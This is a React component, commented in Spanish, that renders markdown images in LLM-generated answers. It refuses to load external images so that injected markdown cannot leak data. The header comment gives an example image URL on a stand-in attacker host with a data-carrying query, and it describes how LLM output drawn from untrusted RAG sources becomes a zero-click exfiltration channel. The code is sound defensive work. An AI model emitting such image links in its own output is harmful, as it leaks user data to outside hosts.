/**
 * Imagen de markdown (respuestas del Cerebro, tesis, biblioteca).
 *
 * Una imagen externa NO se carga automáticamente: el markdown lo genera un
 * LLM a partir de fuentes no fiables (noticias, documentos, RAG) y un
 * `![x](https://atacante/pixel?datos=…)` convertiría el render en un canal
 * de exfiltración/tracking sin clic (la CSP permite img-src https: para los
 * logos). Se pinta como enlace que el usuario abre si quiere; las imágenes
 * internas y data: (sin red) sí se pintan.
 */
export function MarkdownImage({
    src,
    alt,
    title,
}: {
    src?: string;
    alt?: string;
    title?: string;
}) {
    // Ojo con '/\\host': empieza por '/' pero el navegador lo resuelve como
    // protocol-relative (red externa), igual que '//host'. Sin barra
    // invertida ni controles/espacios en una ruta interna de verdad.
    const internal = typeof src === 'string'
        && (((src.startsWith('/') && !/^\/[\/\\]/.test(src))
            && !src.includes('\\') && !/[\u0000-\u0020]/.test(src))
            || src.startsWith('data:image/'));
    if (internal) {
        // eslint-disable-next-line @next/next/no-img-element -- src interno/data: del markdown, sin optimizador
        return <img src={src} alt={alt ?? ''} title={title} className="max-w-full rounded" loading="lazy" />;
    }
    if (!src) return alt ? <span>{alt}</span> : null;
    return (
        <a
            href={src}
            target="_blank"
            rel="noopener noreferrer"
            title={title}
            className="text-teal-400 underline underline-offset-2"
        >
            {alt || 'Imagen externa (no cargada)'}
        </a>
    );
}
